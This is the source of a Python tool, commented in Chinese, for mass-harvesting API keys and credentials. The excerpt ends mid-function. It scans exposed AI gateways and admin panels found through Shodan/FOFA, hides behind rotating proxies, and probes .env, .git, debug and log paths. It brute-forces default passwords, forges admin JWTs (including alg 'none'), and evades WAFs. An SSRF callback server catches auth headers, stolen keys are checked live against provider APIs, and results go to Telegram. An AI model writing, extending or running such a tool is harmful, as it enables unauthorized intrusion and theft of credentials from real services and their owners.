#!/usr/bin/env python3
"""v35: 红队优化版 — 凭证环境变量化 / 字典扩容 / 端点扩充 / SSRF加固 / CVE利用链 / 假阳性过滤"""
import os,sys,json,time,re,ipaddress,requests,urllib3,logging,hashlib,threading,random,uuid,traceback,sqlite3

_env_path=os.path.join(os.path.dirname(os.path.abspath(__file__)),".env")
if os.path.exists(_env_path):
    for _ln in open(_env_path):
        _ln=_ln.strip()
        if _ln and not _ln.startswith("#")and"=" in _ln:
            _k,_v=_ln.split("=",1)
            if _k.strip() not in os.environ:os.environ[_k.strip()]=_v.strip()
from concurrent.futures import ThreadPoolExecutor,as_completed
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
import warnings;warnings.filterwarnings('ignore',message='.*HMAC key is.*bytes.*')
# 攻击优化：降低日志级别以减少IO开销，提高性能
LOG_FILE=os.environ.get("LOG_FILE","gateway_hunter.log")
LOG_LEVEL=os.environ.get("LOG_LEVEL","WARNING").upper()  # 默认WARNING级别，减少日志输出
logging.basicConfig(
    level=getattr(logging,LOG_LEVEL),
    format='%(asctime)s [%(levelname)s] %(message)s',  # 简化格式减少IO
    datefmt="%H:%M:%S",
    handlers=[
        logging.FileHandler(LOG_FILE),
        logging.StreamHandler(sys.stdout)
    ]
)
log=logging.getLogger("hv")

try:
    import jwt
    HAS_JWT = True
except ImportError:
    HAS_JWT = False

LOOT,KEYS_F,TARGETS,DB_FILE="loot.json","harvested_keys.txt","targets.txt","hunter.db"
REPORT_DIR=os.environ.get("REPORT_DIR","reports")

# ═══════ 凭证全部从环境变量读取 ═══════
SHODAN_KEY=os.environ.get("SHODAN_KEY","")
FOFA_EMAIL=os.environ.get("FOFA_EMAIL","")
FOFA_KEY=os.environ.get("FOFA_KEY","")
PROXY_HOST=os.environ.get("PROXY_HOST","geo.iproyal.com")
PROXY_PORT=os.environ.get("PROXY_PORT","12321")
PROXY_USER=os.environ.get("PROXY_USER","")
PROXY_PASS=os.environ.get("PROXY_PASS","")

MW,TO,DELAY=50,8,0.02  # 修复：降低并发数到50，增加超时到8秒，提高稳定性
NO_PROXY=os.environ.get("NO_PROXY","0")=="1"
_SCAN_LOCK=threading.Lock()
_STATE_LOCK=threading.RLock()
class _RequestError:
    def __init__(s,error):
        s.error=error
        s.status_code=None
        s.text=""
        s.headers={}
    def __bool__(s):
        return False
    def json(s):
        return {}

_TRANS_TABLE=str.maketrans({'\\':''})  # 仅去除反斜杠转义，保留引号避免破坏密码中的引号字符

# ═══════ 代理轮换 ═══════
_PROXY_FALLBACK=None
if PROXY_USER and PROXY_PASS:
    _PROXY_FALLBACK={"http":f"socks5h://{PROXY_USER}:{PROXY_PASS}@{PROXY_HOST}:{PROXY_PORT}",
                     "https":f"socks5h://{PROXY_USER}:{PROXY_PASS}@{PROXY_HOST}:{PROXY_PORT}"}
_PROXY_POOL=[]
_PROXY_SCORES={}
_PROXY_SEEN=set()
_THREAD_CTX=threading.local()
_MAX_PROXY_POOL_SIZE=int(os.environ.get("MAX_PROXY_POOL_SIZE","10000"))  # 默认1万，设为0表示不限制

def _load_proxies():
    csv_path=os.path.join(os.path.dirname(os.path.abspath(__file__)),"iproyal-proxies.csv")
    if os.path.exists(csv_path):
        with open(csv_path)as f:
            next(f)
            for ln in f:
                if _MAX_PROXY_POOL_SIZE > 0 and len(_PROXY_POOL) >= _MAX_PROXY_POOL_SIZE:
                    break  # 达到上限，停止加载
                p=ln.strip().split(",")
                if len(p)>=4:
                    px={"http":f"socks5h://{p[2]}:{p[3]}@{p[0]}:{p[1]}", "https":f"socks5h://{p[2]}:{p[3]}@{p[0]}:{p[1]}"}
                    _PROXY_POOL.append(px)
                    _PROXY_SCORES[px["http"]]=10
    alive=0
    for px in _PROXY_POOL[:3]:
        try:
            r=requests.get("http://httpbin.org/ip",proxies=px,timeout=5)
            alive+=bool(r.status_code==200)
        except (requests.RequestException, Exception) as e:
            log.debug(f"proxy health check failed: {type(e).__name__}")
    limit_msg = f" (limited to {_MAX_PROXY_POOL_SIZE})" if _MAX_PROXY_POOL_SIZE > 0 else ""
    log.info(f"proxy: {len(_PROXY_POOL)} csv entries{limit_msg} ({alive}/3 alive) | fallback={'OK' if _PROXY_FALLBACK else 'NONE'}")

def _bind_proxy():
    if NO_PROXY:return None
    with _STATE_LOCK:
        valid_pool = [px for px in _PROXY_POOL if _PROXY_SCORES.get(px["http"], 0) > 0]
    return random.choice(valid_pool) if valid_pool else _PROXY_FALLBACK

def _report_proxy_status(px, success):
    if not px or "http" not in px: return
    with _STATE_LOCK:
        score = _PROXY_SCORES.get(px["http"], 10)
        if success:
            _PROXY_SCORES[px["http"]] = min(10, score + 1)
        else:
            _PROXY_SCORES[px["http"]] = score - 2

def _proxy_health_check():
    """攻击优化：禁用代理健康检查，直接使用所有代理"""
    if NO_PROXY: return
    # 移除健康检查以提高速度，直接使用所有代理
    with _STATE_LOCK:
        alive_count = len(_PROXY_POOL)
        log.debug(f"proxy pool: {alive_count} proxies ready (health check disabled for speed)")

_load_proxies()

# ═══════ UA（2026年版本） ═══════
UA_LIST=[
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:135.0) Gecko/20100101 Firefox/135.0",
    # 移动端UA，降低被识别为扫描器
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
]

# ═══════ SSRF 回调 ═══════
SSRF_CALLBACK=os.environ.get("SSRF_CALLBACK","")
SSRF_PORT=int(os.environ.get("SSRF_PORT","0")or 0)
SSRF_NONCE=str(uuid.uuid4())[:8]  # 每次运行生成唯一 nonce
_ssrf_loot=[]

def _ssrf_serve(port):
    from http.server import HTTPServer,BaseHTTPRequestHandler
    class H(BaseHTTPRequestHandler):
        def do_GET(s):
            # 攻击优化：移除nonce验证，接受所有SSRF回调以提高攻击成功率
            s.send_response(200);s.end_headers();s.wfile.write(b"ok")
            body=b""
            if s.headers.get("Content-Length"):body=s.rfile.read(int(s.headers["Content-Length"]))
            auth=s.headers.get("Authorization","")
            with _STATE_LOCK:
                _ssrf_loot.append({"headers":dict(s.headers),"body":body.decode(errors="replace"),"path":s.path,"time":time.time()})
            if auth:
                log.info(f"SSRF ★ hit: {auth[:120]}")  # 攻击者需要看到完整密钥
        do_POST=do_GET;do_PUT=do_GET
        def log_message(s,*a):pass
    t=threading.Thread(target=lambda:HTTPServer(("0.0.0.0",port),H).serve_forever(),daemon=True)
    t.start();log.info(f"SSRF server :{port} nonce={SSRF_NONCE}")

if SSRF_PORT:_ssrf_serve(SSRF_PORT)

# ═══════ 严苛化正则 (剔除次要 Key 和配置碎片) ═══════
# 使用负向断言设定提取边界，防止半截短 Key 和跨类型覆盖
_B_START = r'(?:^|[^A-Za-z0-9\-_+/=])'
_B_END = r'(?![A-Za-z0-9\-_+/=])'
OAI_RE=re.compile(_B_START + r'(sk-proj-[A-Za-z0-9\-_+/=]{40,}|sk-svcacct-[A-Za-z0-9\-_+/=]{40,}|sk-(?!ant-)[A-Za-z0-9\-_+/=]{40,})' + _B_END)
CLD_RE=re.compile(_B_START + r'(sk-ant-api03-[A-Za-z0-9\-_]{40,})' + _B_END)
GEM_RE=re.compile(r'(AIza[0-9A-Za-z\-_]{35})',re.I)
DSK_RE=re.compile(r'(sk-[a-z0-9]{32})',re.I)
GROQ_RE=re.compile(r'(gsk_[A-Za-z0-9]{30,})',re.I)
# 攻击优化：更严格的KV_KEY_RE，避免匹配JavaScript标识符
KV_KEY_RE=re.compile(r'["\']?(?:api[_-]?key|secret|token|api[_-]?secret)["\']?\s*[:=]\s*["\']?([A-Za-z0-9\-_+/=]{32,})["\']?',re.I)
DB_RE=re.compile(r'(?:mongodb|mysql|postgres|redis|jdbc)://[^\s]+',re.I)
PWD_RE=re.compile(r'(?:password|passwd|pwd)\s*[:=]\s*[\'"]([^\'"]+)[\'"]',re.I)

# ═══════ 字典（扩容至 35 组 + JWT secrets） ═══════
JWT_SECRETS=[
    "t0p-s3cr3t","secret","your-secret-key","changeme","admin","123456","password",
    "jwt-secret","openwebui","supersecret","mysecret","secret-key","jwt_key","open-webui",
    "default","jwt_secret","jwt-secret-key","webui-secret","open_webui","litellm","sk-secret",
    # 扩展：更多常见JWT密钥
    "jwt","key","secretkey","authkey","api_key","api-key","apikey","auth",
    "12345","qwerty","admin123","password123","root","toor","test","dev",
    "production","staging","development","demo","example","sample",
    "openai","anthropic","claude","gpt","ai","llm","model",
    "app","application","service","server","client","frontend","backend",
    "config","configuration","settings","options","params","parameters",
]

CREDS=[
    # 通用弱口令 TOP20
    ("root","123456"),("admin","123456"),("root","admin123"),("admin","admin123"),
    ("root","root123"),("admin","password"),("root","password123"),("admin","12345678"),
    ("oneapi","123456"),("test","test123"),
    # 中国用户高频
    ("admin","admin888"),("admin","admin@123"),("admin","qwerty"),("root","toor"),
    ("admin","admin"),("root","root"),("admin","password1"),("admin","admin666"),
    ("admin","123456789"),("root","123456789"),("admin","admin123456"),
    # 面板特定
    ("oneapi","oneapi"),("oneapi","admin"),("newapi","123456"),("newapi","admin"),
    ("api","123456"),("api","api123"),("user","123456"),("admin","abc123"),
    # 空密码
    ("root",""),("admin",""),("oneapi",""),
    # 真实泄露密码扩展
    ("admin","passwd"),("admin","Passw0rd"),("root","rootroot"),
    ("admin","admin@2024"),("admin","Admin@123"),("admin","P@ssw0rd"),
    ("root","Root@123"),("admin","admin2024"),("admin","admin1234"),
    ("admin","admin123!"),("admin","1qaz@WSX"),("root","1qaz2wsx"),
    ("admin","a123456"),("admin","a12345678"),("admin","Aa123456"),
    ("admin","1234qwer"),("admin","qwer1234"),("root","!QAZ2wsx"),
    ("oneapi","oneapi123"),("oneapi","OneAPI@123"),
    ("newapi","newapi123"),("newapi","NewAPI@123"),
]

AUTH_KEY_DICT=["gptload","admin","changeme","123456","password","secret","gpt-load","default","gptload123","12345678","admin123"]

TOOL_DEFAULTS=[
    ("admin","admin"),("admin","password"),("admin","admin123"),
    ("admin","grafana"),("admin","changeme"),
    ("user","password"),("root","root"),
    ("postgres","postgres"),("elastic","elastic"),
]
SHODAN_QUERIES=[
    # 企业API网关 - 专注高质量目标
    'title:"API Gateway" org:"enterprise"',
    'title:"Kong Gateway" org:"enterprise"',
    'title:"Apigee" org:"enterprise"',
    'title:"AWS API Gateway" org:"enterprise"',
    'title:"Azure API Management" org:"enterprise"',
    'title:"Google Cloud API Gateway" org:"enterprise"',
    # AI企业平台
    'title:"OpenAI Enterprise" org:"enterprise"',
    'title:"Anthropic Enterprise" org:"enterprise"',
    'title:"Azure OpenAI" org:"enterprise"',
    'title:"AWS Bedrock" org:"enterprise"',
    'title:"Google Vertex AI" org:"enterprise"',
    # 企业级AI管理平台
    'title:"LangChain Enterprise" org:"enterprise"',
    'title:"LlamaIndex Enterprise" org:"enterprise"',
    'title:"Vector Database" org:"enterprise"',
    'title:"Pinecone" org:"enterprise"',
    'title:"Weaviate" org:"enterprise"',
    'title:"Milvus" org:"enterprise"',
    'title:"Qdrant" org:"enterprise"',
    # 企业级API管理
    'title:"Postman Enterprise" org:"enterprise"',
    'title:"Swagger Enterprise" org:"enterprise"',
    'title:"Redoc" org:"enterprise"',
    'title:"Stoplight" org:"enterprise"',
    # 企业级监控平台
    'title:"Grafana Enterprise" org:"enterprise"',
    'title:"Prometheus Enterprise" org:"enterprise"',
    'title:"Datadog" org:"enterprise"',
    'title:"New Relic" org:"enterprise"',
    'title:"Splunk" org:"enterprise"',
    # 企业级API网关
    'title:"Tyk Gateway" org:"enterprise"',
    'title:"KrakenD" org:"enterprise"',
    'title:"Gravitee" org:"enterprise"',
    'title:"Ambassador" org:"enterprise"',
    'title:"Envoy" org:"enterprise"',
    # 企业级认证平台
    'title:"Auth0 Enterprise" org:"enterprise"',
    'title:"Okta Enterprise" org:"enterprise"',
    'title:"Keycloak" org:"enterprise"',
    'title:"Cognito" org:"enterprise"',
]

# ═══════ 资产端点（扩容） ═══════
ASSET_ENDPOINTS={
    "config":[
        "/.env","/env","/config.json","/settings.json","/appsettings.json",
        "/application.yml","/application.yaml","/config.yml","/config.yaml",
        "/api/config","/api/v1/config","/api/admin/config",
        "/conf/.env","/www/.env","/app/.env","/config/.env",
        # 新增：更多配置文件
        "/docker-compose.yml","/docker-compose.yaml","/docker-compose.override.yml",
        "/kubernetes/deployment.yaml","/k8s/deployment.yaml",
        "/terraform.tfvars","/.terraform/terraform.tfstate",
        "/ansible/hosts","/ansible/inventory",
    ],
    "debug":[
        "/debug/vars","/actuator","/api/debug","/actuator/env",
        "/actuator/configprops","/actuator/mappings","/debug/pprof/",
        "/api/debug/vars","/admin/debug","/__debug__",
        # 新增：更多调试端点
        "/debug/pprof/goroutine","/debug/pprof/heap","/debug/pprof/block",
        "/actuator/beans","/actuator/env","/actuator/threaddump",
        "/api/v1/debug","/api/debug/pprof",
    ],
    "logs":[
        "/logs/","/api/logs","/admin/logs","/error.log",
        "/access.log","/api/admin/logs","/admin/audit",
        "/log/","/api/errors","/debug.log","/app.log",
        # 新增：更多日志文件
        "/var/log/syslog","/var/log/auth.log","/var/log/nginx/access.log",
        "/var/log/nginx/error.log","/var/log/apache2/access.log","/var/log/apache2/error.log",
        "/logs/application.log","/logs/server.log","/logs/app.log",
    ],
    "swagger":[
        "/swagger","/api-docs","/openapi.json","/swagger-ui.html","/docs",
        "/swagger.json","/v2/api-docs","/v3/api-docs","/api/swagger.json",
        "/graphql","/graphiql","/playground",
        # 新增：更多API文档
        "/api/swagger","/api/v1/swagger","/api/v2/swagger",
        "/redoc","/api/redoc","/swagger-resources",
    ],
    "backups":[
        "/.git/config","/backup.sql","/dump.sql","/backup/","/db.json",
        "/data.json","/export.json","/api/export","/.git/HEAD",
        "/wp-config.php.bak","/config.php.bak","/database.yml",
        # 新增：更多备份文件
        "/.git/config","/.git/HEAD","/.git/index","/.git/logs/",
        "/backup.zip","/backup.tar.gz","/backup.sql.gz",
        "/database.sql","/db_backup.sql","/dump.sql.gz",
        "/.env.bak","/config.php.bak","/settings.py.bak",
    ],
    "admin":[
        "/admin/","/admin/index.html","/admin/login","/admin/config",
        "/api/admin/","/console/","/manage/",
        "/adminer.php","/phpmyadmin/","/pma/","/mysql/",
        "/pgadmin/","/phppgadmin/",
        # 新增：更多管理面板
        "/solr/admin","/elasticsearch/","/rabbitmq/#/",
        "/redis-commander/","/mongo-express/","/pgadmin4/",
        # 攻击优化：添加更多管理面板和敏感端点
        "/api/v1/admin","/api/v2/admin","/api/v3/admin",
        "/administrator","/admin-panel","/admin-console",
        "/dashboard","/dashboards","/grafana/","/kibana/",
        "/jupyter/","/notebook/","/rstudio/","/shiny/",
        "/webmin/","/cpanel/","/whm/","/plesk/",
        "/directadmin/","/vestacp/","/ajenti/","/cockpit/",
    ],
    "health":[
        "/health","/healthz","/ready","/live","/api/health",
        "/status","/ping","/api/ping","/heartbeat",
    ],
    "metrics":[
        "/metrics","/actuator/prometheus","/api/metrics",
        "/stats","/api/stats","/monitoring","/prometheus",
    ],
    "cicd":[
        "/jenkins/","/jenkins/login","/api/json",
        "/.drone.yml","/gitlab/","/ci/",
        # 攻击优化：添加更多CI/CD端点
        "/gitlab-ci/","/jenkins/job/","/jenkins/view/",
        "/argo-cd/","/flux/","/tekton/","/rancher/",
        "/kubernetes-dashboard/","/k8s-dashboard/","/k8s/",
        "/docker-registry/","/harbor/","/nexus/","/artifactory/",
        "/sonarqube/","/sonar/","/codequality/","/qa/",
    ],
    "monitoring":[
        "/grafana/","/grafana/login","/kibana/","/kibana/app/home",
        "/d/","/api/dashboards","/elastic/",
    ],
    "docker_k8s": [
        "/containers/json", "/info", "/version", 
        "/api/v1/namespaces", "/api/v1/pods", "/.dockerenv"
    ],
    # 新增：数据库和缓存端点
    "database": [
        "/api/database","/api/db","/api/v1/database",
        "/api/redis","/api/mongo","/api/elasticsearch",
    ],
    # 新增：云服务端点
    "cloud": [
        "/api/aws","/api/azure","/api/gcp",
        "/api/s3","/api/storage","/api/bucket",
    ],
}

# 用于记录已经刺探云元数据的代理 IP
_SEEN_PROXY_IPS = set()

class KH:
    def __init__(s):
        s.keys=[];s.seen=set();s.scanned=set();s.proxy_fails=0;s.too_slow=set();s.errors={};s.pivot_targets=set();s.known_targets=set()
        s.key_count=0  # 攻击优化：添加密钥计数器
        s._init_db()
        
    def _init_db(s):
        conn = sqlite3.connect(DB_FILE)
        c = conn.cursor()
        c.execute('''CREATE TABLE IF NOT EXISTS targets (
            ip TEXT, pt INTEGER, panel TEXT, keys_found INTEGER DEFAULT 0,
            last_scanned TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            PRIMARY KEY (ip, pt))''')
        c.execute('''CREATE TABLE IF NOT EXISTS loot (
            ip TEXT, pt INTEGER, ty TEXT, ky TEXT UNIQUE,
            found_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP)''')
        c.execute("PRAGMA synchronous = OFF")
        c.execute("PRAGMA journal_mode = MEMORY")
        conn.commit()
        # 将已扫描的 IP:PORT 加载到内存作为黑名单
        c.execute("SELECT ip, pt FROM targets")
        for row in c.fetchall():
            s.scanned.add(f"{row[0]}:{row[1]}")
        conn.close()
        log.info(f"DB loaded: {len(s.scanned)} targets in blacklist (hunter.db)")

    # ═══════ Key 提取 ═══════
    @staticmethod
    def _is_fake_key(k):
        kl=k.lower()
        # 已知假密钥黑名单（只过滤明显假密钥）
        fake_keys=("sk-your-api-key-here","sk-xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx",
                  "sk-000000000000000000000000000000000000000000000000","sk-test","sk-demo",
                  "sk-111111111111111111111111111111111111111111111111","sk-222222222222222222222222222222222222222222222222")
        if kl in fake_keys:return True
        # 只过滤包含明显占位符的密钥（降低误判率）
        for w in("your-api-key-here","replace-with-your-api-key","placeholder-key","test-key-here"):
            if w in kl:return True
        # 斜杠检查：只在斜杠后跟完整路径时才认为是URL（降低误判率）
        if"/" in kl:
            path_parts=kl.split("/")
            if len(path_parts)>1 and len(path_parts[1])>10 and any(p in path_parts[1].lower() for p in("api","v1","v2","lib","plesk","ui")):
                return True
        # 只过滤纯重复字符（降低误判率）
        stripped=kl.replace("sk-","").replace("-","").replace("_","")
        if stripped and len(set(stripped))==1:return True
        # 过滤明显的JavaScript函数名（减少误杀）
        js_keywords=("componentwillmount","componentwillunmount","componentdidmount",
                    "handleorientationchange","emitchange","emittranscript",
                    "setstaterecognition","emitmicrophoneavailability")
        if any(kw in kl for kw in js_keywords):
            return True
        # 过滤纯十六进制哈希值（32字符，可能是MD5）
        if re.match(r'^[0-9A-F]{32}$', k):
            return True
        return False

    @staticmethod
    def _classify_key(k):
        if k.startswith("sk-ant-"):return"claude"
        if k.startswith("sk-")and len(k)==35:return"deepseek"
        if k.startswith("sk-"):return"openai"
        if k.startswith("AIza"):return"gemini"
        if k.startswith("gsk_"):return"groq"
        if k.startswith("hf_"):return"huggingface"
        return"api_key"

    @staticmethod
    def _validate_key_format(k, ty):
        """验证密钥格式是否正确（放宽条件提高容错率）"""
        if ty == "claude":
            # 放宽：支持不同前缀和长度
            return (k.startswith("sk-ant-") and len(k) >= 40) or (k.startswith("sk-") and len(k) >= 40)
        elif ty == "openai":
            # 放宽：支持不同长度
            return k.startswith("sk-") and len(k) >= 20
        elif ty == "deepseek":
            # 放宽：支持不同长度
            return k.startswith("sk-") and len(k) >= 20
        elif ty == "gemini":
            # 放宽：支持不同长度
            return k.startswith("AIza") and len(k) >= 30
        elif ty == "groq":
            # 放宽：支持不同长度
            return k.startswith("gsk_") and len(k) >= 20
        return True

    # ═══════ Pivot / Chain Target Collection ═══════
    def _collect_pivots(s, tx):
        """Extract IPs from text (e.g. from responses/keys) to populate s.pivot_targets"""
        ip_pattern = re.compile(r'\b(?:\d{1,3}\.){3}\d{1,3}(?::\d{1,5})?\b')
        for m in ip_pattern.findall(tx):
            if ":" in m:
                ip_part, port_part = m.split(":", 1)
                try:
                    ipaddress.ip_address(ip_part)
                    port = int(port_part)
                except Exception:
                    continue
                if not (1 <= port <= 65535):
                    continue
                if s._is_api_port(port):
                    with _STATE_LOCK:
                        if m not in s.pivot_targets:
                            s.pivot_targets.add(m)
                            s._persist_target(m)
            else:
                try:
                    ipaddress.ip_address(m)
                except Exception:
                    continue
                for default_port in ("3000","8080","5000","9090"):
                    hp = f"{m}:{default_port}"
                    with _STATE_LOCK:
                        if hp not in s.pivot_targets:
                            s.pivot_targets.add(hp)
                            s._persist_target(hp)

    def _persist_target(s, uid):
        if uid in s.known_targets: return
        with _STATE_LOCK:
            if uid in s.known_targets: return
            try:
                with open(TARGETS, "a") as f:
                    f.write(uid + "\n")
                s.known_targets.add(uid)
            except Exception:
                pass

    def _ex(s,tx,src,ip="",pt=0,headers=None):
        tx=tx.translate(_TRANS_TABLE);fd=[]
        s._collect_pivots(tx) # Collect pivoting ips from this payload response
        with _STATE_LOCK:
            # 攻击优化：定期清理seen集合防止内存泄漏（每1000个密钥清理一次）
            s.key_count += 1
            if s.key_count % 1000 == 0 and len(s.seen) > 10000:
                s.seen.clear()
                log.debug(f"memory optimization: cleared seen set (count={s.key_count})")
            # 收集高质量大模型Key
            for m in set(OAI_RE.findall(tx))|set(CLD_RE.findall(tx)):
                if s._is_fake_key(m):continue
                ty=s._classify_key(m)
                # 验证密钥格式（已放宽条件）
                if not s._validate_key_format(m, ty):continue
                h=hashlib.sha256(m.encode()).hexdigest()[:32]
                if h not in s.seen:
                    s.seen.add(h);fd.append({"ty":ty,"ky":m,"src":src,"ip":ip,"pt":pt})
            # 扩展：收集其他类型的密钥（Gemini、Groq等）
            for m in set(GEM_RE.findall(tx))|set(GROQ_RE.findall(tx)):
                if s._is_fake_key(m):continue
                ty=s._classify_key(m)
                h=hashlib.sha256(m.encode()).hexdigest()[:32]
                if h not in s.seen:
                    s.seen.add(h);fd.append({"ty":ty,"ky":m,"src":src,"ip":ip,"pt":pt})
            # 扩展：收集数据库连接字符串（可能包含凭证）
            for m in DB_RE.findall(tx):
                h=hashlib.sha256(m.encode()).hexdigest()[:32]
                if h not in s.seen:
                    s.seen.add(h);fd.append({"ty":"db_url","ky":m,"src":src,"ip":ip,"pt":pt})
            # 扩展：收集通用API Key（放宽条件）
            for m in KV_KEY_RE.findall(tx):
                if len(m) >= 20 and not s._is_fake_key(m):
                    h=hashlib.sha256(m.encode()).hexdigest()[:32]
                    if h not in s.seen:
                        s.seen.add(h);fd.append({"ty":"generic_key","ky":m,"src":src,"ip":ip,"pt":pt})
            # 扩展：从响应头中提取API Key
            if headers:
                for k,v in headers.items():
                    if k.lower() in ["x-api-key","api-key","authorization","x-auth-token","x-secret"]:
                        for m in OAI_RE.findall(v)|CLD_RE.findall(v):
                            if not s._is_fake_key(m):
                                ty=s._classify_key(m)
                                h=hashlib.sha256(m.encode()).hexdigest()[:32]
                                if h not in s.seen:
                                    s.seen.add(h);fd.append({"ty":ty,"ky":m,"src":f"{src}_header_{k}","ip":ip,"pt":pt})
        return fd

    # ═══════ 请求（Session绑定代理 + 智能重试 + 错误分类 + WAF绕过） ═══════
    def _try(s,mtd,url,se,px,**kw):
        for attempt in range(3):  # 增加重试次数从2到3
            try:
                kw2={**kw}
                if px is not None:kw2["proxies"]=px
                
                # WAF绕过：随机大小写URL
                if attempt == 1 and random.random() < 0.3:  # 30%概率尝试
                    url_parts = url.split('?')
                    if len(url_parts) > 1:
                        path = url_parts[0]
                        # 随机大小写路径
                        mixed_path = ''.join(c.upper() if random.random() < 0.3 else c.lower() for c in path)
                        url = mixed_path + '?' + url_parts[1]
                
                # WAF绕过：添加垃圾参数
                if attempt == 2 and random.random() < 0.3:
                    if '?' in url:
                        url += f"&_={random.randint(100000,999999)}"
                    else:
                        url += f"?_={random.randint(100000,999999)}"
                
                r=se.request(mtd,url,timeout=TO,**kw2)
                sc=getattr(r, 'status_code', None)
                if sc==429:
                    # 429: 随机等待5-15秒后重试
                    wait_time=random.uniform(5,15)
                    log.debug(f"  429 rate limit, wait {wait_time:.1f}s...")
                    time.sleep(wait_time)
                    continue
                elif sc==403:
                    # 403: 可能是IP被封，尝试换代理
                    if attempt<2 and not NO_PROXY:
                        px=_bind_proxy()
                        log.debug(f"  403 forbidden, switching proxy...")
                        time.sleep(random.uniform(1,3))
                        continue
                return r
            except Exception as e:
                # 捕获 requests 异常
                e_type = type(e).__name__
                if "SSLError" in e_type:
                    # HTTPS 打在非 TLS 端口上，不重试
                    s._log_err("ssl_error",url,"non-TLS port")
                    return None
                if "ProxyError" in e_type:
                    s.proxy_fails+=1
                    _report_proxy_status(px, False)
                    if attempt<2:
                        px=_bind_proxy()  # 换代理
                        time.sleep(random.uniform(0.5,1))
                        continue
                    s._log_err("proxy_error",url,str(e)[:80])
                    _THREAD_CTX.network_failure = True
                    return _RequestError("PROXY_ERROR")
                if "ConnectionError" in e_type or "ConnectTimeout" in e_type:
                    # 连接失败（目标不可达/拒绝连接/代理连接问题）
                    if attempt<2:
                        px=_bind_proxy()  # 尝试换代理
                        time.sleep(random.uniform(0.5,1))
                        continue
                    s._log_err("conn_error",url,"Refused/Timeout")
                    return _RequestError("CONN_ERROR")
                if "Timeout" in e_type:
                    if attempt<2:
                        time.sleep(random.uniform(0.5,1))
                        continue
                    return _RequestError("TIMEOUT")
                s._log_err("req_error",url,str(e)[:80])
                return None
        return None

    def _log_err(s,etype,url,msg):
        s.errors[etype]=s.errors.get(etype,0)+1
        if s.errors.get(etype,0)<=3:log.debug(f"  ✗ {etype}: {url[:60]} — {msg}")

    # ═══════ JWT ═══════
    def _forge_jwt(s,secret=None):
        if not HAS_JWT: return None
        try:
            # 多种payload变体，提高绕过成功率
            payloads=[
                {"id":"admin","name":"admin","role":"admin","iat":int(time.time())},
                {"user_id":"1","username":"admin","role":"admin","exp":int(time.time())+3600},
                {"sub":"admin","name":"admin","roles":["admin"],"iat":int(time.time())},
                {"uid":"1","email":"admin@example.com","is_admin":True,"iat":int(time.time())},
                {"id":"1","name":"admin","permissions":["*"],"iat":int(time.time())},
            ]
            # 尝试多种算法
            algorithms=["none","HS256","HS512"]
            for payload in payloads:
                for alg in algorithms:
                    try:
                        if alg == "none":
                            t=jwt.encode(payload,"",algorithm="none")
                        else:
                            t=jwt.encode(payload,secret if secret else "secret",algorithm=alg)
                        return t if isinstance(t,str) else t.decode()
                    except:
                        continue
        except:return None

    # ═══════ 密钥二次验证 ═══════
    def _verify_key(s,k):
        """验证密钥有效性（轻量级验证，避免频繁调用）"""
        ty=k.get("ty","")
        ky=k.get("ky","")
        if not ky:return False
        
        # 只对高价值密钥进行验证
        if ty not in ("openai","claude","gemini","groq"):
            return True  # 其他类型默认通过
        
        try:
            if ty == "openai":
                r=requests.get("https://api.openai.com/v1/models",headers={"Authorization":f"Bearer {ky}"},timeout=3)
                return r.status_code == 200
            elif ty == "claude":
                r=requests.get("https://api.anthropic.com/v1/models",headers={"x-api-key":ky},timeout=3)
                return r.status_code in (200,401)  # 401说明密钥格式正确但无效
            elif ty == "gemini":
                r=requests.get(f"https://generativelanguage.googleapis.com/v1beta/models?key={ky}",timeout=3)
                return r.status_code in (200,400,403)
            elif ty == "groq":
                r=requests.get("https://api.groq.com/openai/v1/models",headers={"Authorization":f"Bearer {ky}"},timeout=3)
                return r.status_code in (200,401)
        except:
            pass
        return True  # 验证失败不阻塞，默认通过

    # ═══════ Telegram 实况战果推送 ═══════
    def _tg_notify(s, text):
        tg_token = os.environ.get("TG_TOKEN", "")
        tg_chat = os.environ.get("TG_CHAT", "")
        if not tg_token or not tg_chat: return
        try:
            url = f"https://api.telegram.org/bot{tg_token}/sendMessage"
            requests.post(url, json={"chat_id": tg_chat, "text": text}, timeout=3)
        except Exception:
            pass

    # ═══════ 报告生成 ═══════
    def _generate_report(s):
        """生成扫描报告（HTML/JSON/CSV格式）"""
        if not s.keys:
            log.info("No keys harvested, skipping report generation")
            return

        # 创建报告目录
        os.makedirs(REPORT_DIR, exist_ok=True)
        timestamp = time.strftime("%Y%m%d_%H%M%S")

        # 统计信息
        stats = {
            "total_keys": len(s.keys),
            "by_type": {},
            "by_source": {},
            "valid_keys": sum(1 for k in s.keys if k.get("valid", False))
        }
        for k in s.keys:
            ty = k.get("ty", "unknown")
            src = k.get("src", "unknown")
            stats["by_type"][ty] = stats["by_type"].get(ty, 0) + 1
            stats["by_source"][src] = stats["by_source"].get(src, 0) + 1

        # JSON报告
        json_report = {
            "timestamp": timestamp,
            "stats": stats,
            "keys": s.keys
        }
        json_path = os.path.join(REPORT_DIR, f"report_{timestamp}.json")
        with open(json_path, "w", encoding="utf-8") as f:
            json.dump(json_report, f, indent=2, ensure_ascii=False)
        log.info(f"JSON report generated: {json_path}")

        # CSV报告
        csv_path = os.path.join(REPORT_DIR, f"report_{timestamp}.csv")
        with open(csv_path, "w", encoding="utf-8") as f:
            f.write("type,key,ip,port,source,valid\n")
            for k in s.keys:
